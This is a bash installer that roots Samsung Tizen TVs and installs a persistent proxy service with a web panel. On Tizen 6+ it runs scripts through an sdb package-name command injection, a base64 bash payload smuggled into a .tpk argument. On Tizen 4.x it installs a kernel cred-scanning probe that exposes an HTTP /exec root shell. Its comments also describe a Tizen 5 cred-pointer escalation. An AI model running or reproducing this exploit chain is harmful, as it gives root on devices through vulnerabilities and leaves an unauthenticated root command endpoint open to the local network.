#!/usr/bin/env bash
# One-shot installer for a Samsung Tizen TV (developer mode + sdb).
# Detects the Tizen version first, then dispatches:
#   Tizen 4.x  -> rootprobe4 WGT service + in-memory root scan + JS ELF loader
#   Tizen 5.x  -> no public persistent root; --try-tizen5 runs the 4.x probe for diagnostics
#   Tizen 6.0+ -> sdb package-name injection + archive-root + dotnet/goloader
# Usage: scripts/install.sh <TV_IP> [--skip-build] [--sdb PATH] [--tizen PATH]
#                            [--tizen-profile NAME] [--try-tizen5]
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
BUILD_DIR="${OUT_DIR:-$ROOT/build}"
case "$BUILD_DIR" in /*) ;; *) BUILD_DIR="$ROOT/$BUILD_DIR" ;; esac
APP_DIR="/opt/usr/home/owner/share/samxraytv"
UNIT_DIR="/opt/usr/home/owner/.config/systemd/user"
STAGE_SCRIPT="/home/owner/share/tmp/sdk_tools/.samxraytv-install.sh"
SDB_BIN="${SDB:-sdb}"
TIZEN_BIN="${TIZEN:-}"
TIZEN_PROFILE="${TIZEN_PROFILE:-samxraytv}"
SKIP_BUILD=0
TRY_TIZEN5=0
TV_IP=""

usage() {
  echo "usage: $0 <TV_IP> [--skip-build] [--sdb /path/to/sdb] [--tizen /path/to/tizen]" >&2
  echo "       [--tizen-profile NAME] [--try-tizen5]" >&2
  exit 2
}

while [ $# -gt 0 ]; do
  case "$1" in
    --skip-build) SKIP_BUILD=1 ;;
    --sdb) shift; SDB_BIN="${1:-}" ;;
    --tizen) shift; TIZEN_BIN="${1:-}" ;;
    --tizen-profile) shift; TIZEN_PROFILE="${1:-}" ;;
    --try-tizen5) TRY_TIZEN5=1 ;;
    -h|--help) usage ;;
    -*) usage ;;
    *) TV_IP="$1" ;;
  esac
  shift
done
[ -n "$TV_IP" ] || usage
command -v "$SDB_BIN" >/dev/null 2>&1 || { echo "sdb not found: $SDB_BIN" >&2; exit 1; }
command -v curl >/dev/null 2>&1 || { echo "curl not found" >&2; exit 1; }

SERIAL=""
connect_sdb() {
  local port
  for port in 26101 26102; do
    "$SDB_BIN" connect "$TV_IP:$port" >/dev/null 2>&1 || true
  done
  for port in 26101 26102; do
    if "$SDB_BIN" devices 2>/dev/null | awk -v s="$TV_IP:$port" '$1==s && $2=="device" {found=1} END{exit !found}'; then
      SERIAL="$TV_IP:$port"
      return 0
    fi
  done
  return 1
}
connect_sdb || { echo "sdb: TV $TV_IP not reachable on 26101/26102" >&2; "$SDB_BIN" devices >&2 || true; exit 1; }
echo "==> sdb $SERIAL"

# Version gate: no build, signing or push happens before this branch.
CAP="$("$SDB_BIN" -s "$SERIAL" capability 2>/dev/null || true)"
PLATFORM="$(printf '%s\n' "$CAP" | sed -n 's/^platform_version://p' | tr -d '\r' | head -n 1)"
if [ -z "$PLATFORM" ]; then
  echo "error: could not read platform_version from sdb capability" >&2
  exit 1
fi
PLATFORM_MAJOR="${PLATFORM%%.*}"
case "$PLATFORM_MAJOR" in ''|*[!0-9]*) echo "error: unexpected Tizen version '$PLATFORM'" >&2; exit 1 ;; esac
echo "==> Tizen $PLATFORM"

tv_push() {
  "$SDB_BIN" -s "$SERIAL" push "$1" "$2" >/dev/null
}

ensure_geo() {
  GEOIP="$BUILD_DIR/tv/geoip.dat"
  GEOSITE="$BUILD_DIR/tv/geosite.dat"
  if [ ! -f "$GEOIP" ]; then
    echo "    downloading geoip.dat"
    curl -fsSL -o "$GEOIP" \
      "https://github.com/Loyalsoldier/v2ray-rules-dat/releases/latest/download/geoip.dat"
  fi
  if [ ! -f "$GEOSITE" ]; then
    echo "    downloading geosite.dat"
    curl -fsSL -o "$GEOSITE" \
      "https://github.com/Loyalsoldier/v2ray-rules-dat/releases/latest/download/geosite.dat"
  fi
}

tizen5_guide() {
  cat >&2 <<'EOF'
Tizen 5.x: no universal public root exists as of 2026.

What is known:
  * The Tizen 4.x WGT probe does not reach cred on Tizen 5.0: cred lives in the
    blocked 0x40000000-0x60000000 window, while /dev/sdp_mem only exposes
    0x60000000-0x80000000 (checked on UE50RU7179, T-MSLDEUC-1500.9, kernel 4.1.10).
  * Research route (fabge/musel-tizen-research): an owner-signed app reads
    /dev/sdp_mem, borrows the cred pointer of a uid-0 worker daemon
    (task_struct + 0x26c) and calls capset. uid 0 + SMACK System, volatile per
    boot, no persistence, no ready-to-run tool. A naive autoroot attempt
    panicked the kernel on that TV.
  * 2019 Muse.M only (e.g. GQ65Q70RGTXZG, T-MSMDEUC-1500.9):
    Luminger/samsung-tv-usb-root (exFAT USB exploit, AGPL-3.0).

Options:
  * Re-run with --try-tizen5 to install the same rootprobe4 WGT service and read
    /diag and /tmp/rootprobe-escalate.log on the TV. If the cred scan succeeds on
    your firmware, the installer continues; otherwise it stops with diagnostics.
  * On Muse.M use the USB exploit repos above instead.
EOF
}

resolve_tizen() {
  if [ -n "$TIZEN_BIN" ] && command -v "$TIZEN_BIN" >/dev/null 2>&1; then
    return 0
  fi
  if [ -z "${TIZEN:-}" ] && command -v tizen >/dev/null 2>&1; then
    TIZEN_BIN="$(command -v tizen)"
    return 0
  fi
  local c
  for c in "$HOME/tizen-studio/tools/ide/bin/tizen" \
           "/opt/tizen-studio/tools/ide/bin/tizen" \
           "/usr/local/tizen-studio/tools/ide/bin/tizen" \
           "${TIZEN_STUDIO_HOME:-}/tools/ide/bin/tizen"; do
    if [ -n "$c" ] && [ -x "$c" ]; then
      TIZEN_BIN="$c"
      return 0
    fi
  done
  echo "error: Tizen Studio CLI ('tizen') not found; it is required for the Tizen 4.x WGT route." >&2
  echo "       Pass --tizen /path/to/tizen or set TIZEN=/path/to/tizen." >&2
  exit 1
}

ensure_tizen_profile() {
  local keys="$BUILD_DIR/keys" pwd_file p12 pass out gen_dir
  mkdir -p "$keys"
  pwd_file="$keys/tizen4.pwd"
  p12="$keys/tizen4-author.p12"
  if [ ! -f "$pwd_file" ]; then
    head -c 12 /dev/urandom | od -An -tx1 | tr -d ' \n' > "$pwd_file"
    chmod 600 "$pwd_file"
  fi
  pass="$(cat "$pwd_file")"
  if [ ! -f "$p12" ]; then
    echo "==> creating Tizen author certificate ($p12)"
    local cert_name="samxraytv-author-$(date +%s)"
    if ! out="$("$TIZEN_BIN" certificate -a samxraytv -f "$cert_name" -p "$pass" -c RU \
          -n SamXrayTV -e samxraytv@example.com 2>&1)"; then
      echo "$out" >&2
      echo "error: tizen certificate failed" >&2
      exit 1
    fi
    gen_dir="$(printf '%s\n' "$out" | sed -n "s/.*has been generated in '\(.*\)'.*/\1/p" | tail -n 1)"
    if [ -z "$gen_dir" ] || [ ! -f "$gen_dir/$cert_name.p12" ]; then
      echo "$out" >&2
      echo "error: $cert_name.p12 not found after tizen certificate" >&2
      exit 1
    fi
    cp "$gen_dir/$cert_name.p12" "$p12"
    chmod 600 "$p12"
  fi
  if ! "$TIZEN_BIN" security-profiles list 2>/dev/null | grep -qE "^${TIZEN_PROFILE}[[:space:]]"; then
    echo "==> adding Tizen security profile '$TIZEN_PROFILE'"
    "$TIZEN_BIN" security-profiles add -f -n "$TIZEN_PROFILE" -a "$p12" -p "$pass" >/dev/null
  fi
}

wait_tizen4_root() {
  local attempts="${1:-30}" i diag
  for i in $(seq 1 "$attempts"); do
    diag="$(curl -fsS --noproxy '*' -m 3 "http://$TV_IP:18734/diag" 2>/dev/null || true)"
    if printf '%s\n' "$diag" | grep -q '^root=true$'; then
      printf '%s\n' "$diag" | head -n 3
      return 0
    fi
    sleep 1
  done
  return 1
}

tv4_exec() {
  local script="$1" resp
  if ! resp="$(curl -fsS --noproxy '*' -m 25 -G --data-urlencode "cmd=$script" \
      "http://$TV_IP:18734/exec" 2>&1)"; then
    echo "error: /exec request failed: $resp" >&2
    return 1
  fi
  if ! printf '%s\n' "$resp" | head -n 1 | grep -q '^rc=0$'; then
    echo "error: TV command failed:" >&2
    printf '%s\n' "$resp" >&2
    return 1
  fi
}

install_tizen4() {
  local experimental="${1:-0}"
  local wgt_dir="$BUILD_DIR/tizen4/wgt" out diag i ok
  local stage="/home/owner/share/tmp/sdk_tools"

  command -v gzip >/dev/null 2>&1 || { echo "error: gzip not found (needed to pack geo data)" >&2; exit 1; }
  if [ "$SKIP_BUILD" -eq 0 ]; then
    echo "==> building Tizen 4.0 artifacts"
    bash "$ROOT/scripts/build.sh" --tizen4
  fi
  for f in tv/samxraytv tv/elfloader.js tv/samxray-service.js tv/samxraytv.service \
           tizen4/wgt/config.xml tizen4/wgt/service/service.js; do
    [ -f "$BUILD_DIR/$f" ] || {
      echo "missing $BUILD_DIR/$f (run scripts/build.sh --tizen4 or unpack a release archive)" >&2
      exit 1
    }
  done

  ensure_geo
  gzip -cn "$GEOIP" > "$GEOIP.gz"
  gzip -cn "$GEOSITE" > "$GEOSITE.gz"

  # Idempotent path: a running root shell means the WGT is already in place.
  diag="$(wait_tizen4_root 2 || true)"
  if [ -n "$diag" ]; then
    echo "==> rootprobe4 already running as root (skipping install)"
  else
    resolve_tizen
    ensure_tizen_profile

    echo "==> probing existing rootprobe4.Service"
    if out="$("$TIZEN_BIN" run -p rootprobe4.Service -s "$TV_IP:26101" 2>&1)"; then
      diag="$(wait_tizen4_root 15 || true)"
    fi

    if [ -z "$diag" ]; then
      echo "==> packaging rootprobe4.wgt (profile: $TIZEN_PROFILE)"
      rm -f "$wgt_dir/rootprobe4.wgt" "$wgt_dir/signature1.xml" \
            "$wgt_dir/author-signature.xml" "$wgt_dir/.manifest.tmp"
      if ! out="$(cd "$wgt_dir" && "$TIZEN_BIN" package -t wgt -s "$TIZEN_PROFILE" -- "$wgt_dir" 2>&1)"; then
        echo "$out" >&2
        echo "error: tizen package failed" >&2
        exit 1
      fi
      [ -f "$wgt_dir/rootprobe4.wgt" ] || {
        echo "$out" >&2
        echo "error: rootprobe4.wgt was not produced" >&2
        exit 1
      }

      echo "==> installing rootprobe4 on $TV_IP"
      local install_out="" install_ok=0
      if install_out="$(cd "$wgt_dir" && "$TIZEN_BIN" install -n rootprobe4.wgt -s "$TV_IP:26101" 2>&1)" && \
         printf '%s\n' "$install_out" | grep -q 'install completed'; then
        install_ok=1
      fi
      if [ "$install_ok" -eq 1 ]; then
        echo "==> starting rootprobe4.Service"
        if ! out="$("$TIZEN_BIN" run -p rootprobe4.Service -s "$TV_IP:26101" 2>&1)"; then
          echo "$out" >&2
          echo "error: tizen run failed" >&2
          exit 1
        fi
      else
        # 118012: a rootprobe4 with another signature is already installed; start it.
        echo "    install did not complete; trying existing rootprobe4.Service"
        if ! out="$("$TIZEN_BIN" run -p rootprobe4.Service -s "$TV_IP:26101" 2>&1)"; then
          [ -n "$install_out" ] && printf '%s\n' "$install_out" >&2
          echo "$out" >&2
          echo "error: rootprobe4 could not be installed or started (storage full? signing mismatch?)" >&2
          exit 1
        fi
      fi
      echo "==> waiting for root shell on :18734"
      diag="$(wait_tizen4_root 30 || true)"
    fi

    if [ -z "$diag" ]; then
      echo "error: rootprobe4 service did not reach root=true" >&2
      diag="$(curl -fsS --noproxy '*' -m 3 "http://$TV_IP:18734/diag" 2>/dev/null || true)"
      [ -n "$diag" ] && printf '%s\n' "$diag" >&2
      if [ "$experimental" -eq 1 ]; then
        echo "Tizen 5.x probe did not reach uid 0; see the research routes printed by --help/README." >&2
      fi
      exit 1
    fi
    printf '%s\n' "$diag"
  fi

  echo "==> pushing runtime files to sdk_tools"
  tv_push "$BUILD_DIR/tv/samxraytv" "$stage/samxraytv"
  tv_push "$BUILD_DIR/tv/elfloader.js" "$stage/elfloader.js"
  tv_push "$BUILD_DIR/tv/samxray-service.js" "$stage/samxray-service.js"
  tv_push "$BUILD_DIR/tv/samxraytv.service" "$stage/samxraytv.service"
  tv_push "$GEOIP.gz" "$stage/geoip.dat.gz"
  tv_push "$GEOSITE.gz" "$stage/geosite.dat.gz"

  echo "==> moving files into $APP_DIR"
  tv4_exec "mkdir -p '$APP_DIR' '$UNIT_DIR/default.target.wants' && mv -f '$stage/samxraytv' '$APP_DIR/samxraytv' && mv -f '$stage/elfloader.js' '$APP_DIR/elfloader.js' && mv -f '$stage/geoip.dat.gz' '$APP_DIR/geoip.dat.gz' && mv -f '$stage/geosite.dat.gz' '$APP_DIR/geosite.dat.gz' && mv -f '$stage/samxray-service.js' '$APP_DIR/samxray-service.js' && mv -f '$stage/samxraytv.service' '$UNIT_DIR/samxraytv.service'"
  tv4_exec "chmod 755 '$APP_DIR/samxraytv' && chmod 644 '$APP_DIR/elfloader.js' '$APP_DIR/samxray-service.js' '$APP_DIR/geoip.dat.gz' '$APP_DIR/geosite.dat.gz' '$UNIT_DIR/samxraytv.service' && ln -sf '$UNIT_DIR/samxraytv.service' '$UNIT_DIR/default.target.wants/samxraytv.service' && chown -R 5001:100 '$UNIT_DIR'"
  tv4_exec "export XDG_RUNTIME_DIR=/run/user/5001 DBUS_SESSION_BUS_ADDRESS='kernel:path=/sys/fs/kdbus/5001-user/bus'; systemctl --user daemon-reload >/dev/null 2>&1 || true"

  echo "==> cold-boot unit installed: $UNIT_DIR/samxraytv.service"

  echo "==> waiting for web panel http://$TV_IP:18080"
  ok=0
  for i in $(seq 1 45); do
    sleep 2
    if curl -fsS --noproxy '*' -m 4 "http://$TV_IP:18080/api/status" >/dev/null 2>&1; then
      ok=1
      break
    fi
  done
  if [ "$ok" -ne 1 ]; then
    echo "panel did not answer; check /tmp/rootprobe-service.log, $APP_DIR/daemon.out and $APP_DIR/app.log on the TV" >&2
    exit 1
  fi
  curl -fsS --noproxy '*' -m 4 "http://$TV_IP:18080/api/status"
  echo
  echo "==> installed. open http://$TV_IP:18080 to load a subscription URL."
}

install_tizen6() {
  if [ "$SKIP_BUILD" -eq 0 ]; then
    bash "$ROOT/scripts/build.sh"
  fi
  for f in tv/samxraytv tv/goloader.dll aroot/pkg.tar.gz; do
    [ -f "$BUILD_DIR/$f" ] || { echo "missing $BUILD_DIR/$f (run scripts/build.sh first or unpack a release archive)" >&2; exit 1; }
  done
  bash "$ROOT/scripts/sign.sh" "$BUILD_DIR"
  for f in aroot/pkg.tar.gz.signature aroot/public.pem; do
    [ -f "$BUILD_DIR/$f" ] || { echo "missing $BUILD_DIR/$f after signing" >&2; exit 1; }
  done

  # Runs a script on the TV as the sdb user through the SDB package-name
  # injection (SVE-2025-50109 foothold used by samsung-tv-root).
  tv_sh() {
    local tmp="$BUILD_DIR/.tv_step.sh"
    printf '%s\n' "$1" > "$tmp"
    tv_push "$tmp" "$STAGE_SCRIPT"
    local cmd=". $STAGE_SCRIPT"
    local b64
    b64="$(printf '%s' "$cmd" | base64 | tr -d '\n')"
    local arg="0 appinstall tpk new2.tpk\`printf\${IFS}%s\${IFS}${b64}|base64\${IFS}-d|bash\`.tpk"
    "$SDB_BIN" -s "$SERIAL" shell "$arg" >/dev/null 2>&1 || true
    sleep 3
  }

  echo "==> preparing TV directories"
  tv_sh "mkdir -p '$APP_DIR' '$APP_DIR/aroot' '$UNIT_DIR/default.target.wants' /home/owner/share/tmp/sdk_tools"

  echo "==> pushing runtime files"
  for f in samxraytv goloader.dll goloader.runtimeconfig.json \
           samxraytv-boot.dll samxraytv-boot.runtimeconfig.json \
           samxraytv-proxy.dll samxraytv-proxy.runtimeconfig.json \
           ads_hosts watchdog.sh; do
    tv_push "$BUILD_DIR/tv/$f" "$APP_DIR/$f"
  done

  for f in private.pem pkg.tar.gz pkg.tar.gz.signature public.pem passwd \
           SamsungTvArchiveRoot.dll SamsungTvArchiveRoot.runtimeconfig.json sdb_launch.sh; do
    [ -f "$BUILD_DIR/aroot/$f" ] || continue
    case "$f" in private.pem) continue ;; esac
    tv_push "$BUILD_DIR/aroot/$f" "$APP_DIR/aroot/$f"
  done

  echo "==> geo assets"
  ensure_geo
  tv_push "$GEOIP" "$APP_DIR/geoip.dat"
  tv_push "$GEOSITE" "$APP_DIR/geosite.dat"

  echo "==> systemd user units"
  cat > "$BUILD_DIR/samxraytv-boot.service" <<EOF
[Unit]
Description=SamXrayTV boot hook
After=basic.target

[Service]
Type=oneshot
ExecStart=/usr/bin/dotnet $APP_DIR/samxraytv-boot.dll $TV_IP

[Install]
WantedBy=default.target
EOF
  cat > "$BUILD_DIR/samxraytv-proxy.service" <<EOF
[Unit]
Description=SamXrayTV SDB proxy 26102 to 26101
After=samxraytv-boot.service

[Service]
Type=simple
ExecStart=/usr/bin/dotnet $APP_DIR/samxraytv-proxy.dll $TV_IP
Restart=always
RestartSec=1

[Install]
WantedBy=default.target
EOF
  tv_push "$BUILD_DIR/samxraytv-boot.service" "$UNIT_DIR/samxraytv-boot.service"
  tv_push "$BUILD_DIR/samxraytv-proxy.service" "$UNIT_DIR/samxraytv-proxy.service"

  tv_sh "chmod 755 '$APP_DIR/samxraytv' '$APP_DIR/watchdog.sh' '$APP_DIR/aroot/sdb_launch.sh' && chmod 644 '$UNIT_DIR/samxraytv-boot.service' '$UNIT_DIR/samxraytv-proxy.service' && ln -sf '$UNIT_DIR/samxraytv-boot.service' '$UNIT_DIR/default.target.wants/samxraytv-boot.service' && ln -sf '$UNIT_DIR/samxraytv-proxy.service' '$UNIT_DIR/default.target.wants/samxraytv-proxy.service'"

  echo "==> starting root hook (archive-root package)"
  tv_sh ". '$APP_DIR/aroot/sdb_launch.sh'"

  echo "==> waiting for web panel http://$TV_IP:18080"
  local ok=0
  for _ in $(seq 1 30); do
    sleep 2
    if curl -fsS --noproxy '*' -m 4 "http://$TV_IP:18080/api/status" >/dev/null 2>&1; then
      ok=1
      break
    fi
  done
  if [ "$ok" -ne 1 ]; then
    echo "panel did not answer; check $APP_DIR/rootboot.log, watchdog.log, app.log on the TV" >&2
    exit 1
  fi
  curl -fsS --noproxy '*' -m 4 "http://$TV_IP:18080/api/status"
  echo
  echo "==> installed. open http://$TV_IP:18080 to load a subscription URL."
}

case "$PLATFORM_MAJOR" in
  4)
    install_tizen4 0
    ;;
  5)
    if [ "$TRY_TIZEN5" -eq 1 ]; then
      echo "==> Tizen 5.x: experimental probe (persistent root is not guaranteed)"
      install_tizen4 1
    else
      tizen5_guide
      exit 3
    fi
    ;;
  *)
    if [ "$PLATFORM_MAJOR" -ge 6 ]; then
      install_tizen6
    else
      echo "error: unsupported Tizen $PLATFORM (supported: 4.x, 5.x experimental, 6.0+)." >&2
      exit 1
    fi
    ;;
esac
